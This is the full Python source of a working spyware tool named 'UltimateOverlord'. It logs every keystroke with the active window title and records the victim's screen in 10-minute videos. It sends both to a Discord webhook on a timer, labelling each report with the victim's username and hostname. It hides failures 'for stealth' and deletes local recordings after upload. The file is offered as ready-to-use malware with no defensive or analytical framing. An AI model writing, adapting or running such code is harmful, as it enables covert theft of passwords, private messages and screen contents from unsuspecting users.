import pynput.keyboard
import threading
import cv2
import numpy as np
import requests
import os
import time
import socket
import platform
import mss  
from datetime import datetime
import pygetwindow as gw

# --- CONFIGURATION ---
WEBHOOK_URL = "YOUR_WEBHOOK_HERE"
RECORD_TIME = 600  # 10 Minutes per video
LOG_TIME = 300     # 5 Minutes per log report

# VICTIM IDENTIFICATION 
HOSTNAME = socket.gethostname()
USER = os.getlogin()
VICTIM_ID = f"{USER}@{HOSTNAME}_{platform.system()}"

class UltimateOverlord:
    def __init__(self):
        self.log = f"🚀 [SYSTEM ONLINE]\nTarget: {VICTIM_ID}\nTime: {datetime.now()}\n{'-'*30}\n"
        self.current_window = ""
        self.active = True 

    def send_to_discord(self, msg, file_path=None):
        payload = {"content": f"📡 **REPORT FROM: {VICTIM_ID}**\n{msg}"}
        try:
            if file_path and os.path.exists(file_path):
                with open(file_path, "rb") as f:
                    requests.post(WEBHOOK_URL, data=payload, files={"file": f})
            else:
                requests.post(WEBHOOK_URL, data=payload)
        except:
            pass # Silent failure for stealth

    def recorder_thread(self):
        # MSS Engine Start - High Resolution Support
        with mss.mss() as sct:
            while self.active:
                # .avi and XVID use kar rahe hain for 100% Windows support
                fn = f"rec_{datetime.now().strftime('%H%M%S')}.avi"
                monitor = sct.monitors[1]
                screen_size = (monitor["width"], monitor["height"])
                
                # HD Codec Configuration
                fourcc = cv2.VideoWriter_fourcc(*"XVID")
                out = cv2.VideoWriter(fn, fourcc, 20.0, screen_size)

                start_time = time.time()
                while (time.time() - start_time) < RECORD_TIME and self.active:
                    # Capturing via MSS 
                    sct_img = sct.grab(monitor)
                    frame = np.array(sct_img)
                    # Converting BGRA to BGR
                    frame = cv2.cvtColor(frame, cv2.COLOR_BGRA2BGR)
                    out.write(frame)
                
                out.release()
                self.send_to_discord("🎥 **HD Video Captured (XVID/AVI)**", fn)
                
                # Cleanup
                if os.path.exists(fn):
                    os.remove(fn)

    def log_thread(self):
        while self.active:
            time.sleep(LOG_TIME)
            if self.log.strip() != "" and self.active:
                self.send_to_discord(f"⌨️ **Keystroke Logs:**\n```{self.log}```")
                self.log = "" 

    def on_press(self, key):
        if not self.active:
            return False
        try:
            # Active Window Tracking logic
            active_win = gw.getActiveWindowTitle()
            if active_win != self.current_window:
                self.current_window = active_win
                self.log += f"\n\n[APP: {self.current_window}]\n"
            
            current_key = str(key.char)
        except AttributeError:
            if key == key.space: current_key = " "
            elif key == key.enter: current_key = " [ENTER]\n"
            elif key == key.backspace: current_key = " [BACKSPACE] "
            else: current_key = f" [{str(key)}] "
        
        self.log += current_key

    def start(self):
        self.send_to_discord("✅ Monitoring System Engaged. Target Acquired.")
        
        # Parallel Execution Architecture
        threading.Thread(target=self.recorder_thread, daemon=True).start()
        threading.Thread(target=self.log_thread, daemon=True).start()
        
        with pynput.keyboard.Listener(on_press=self.on_press) as listener:
            listener.join()

if __name__ == "__main__":
    bot = UltimateOverlord()
    bot.start()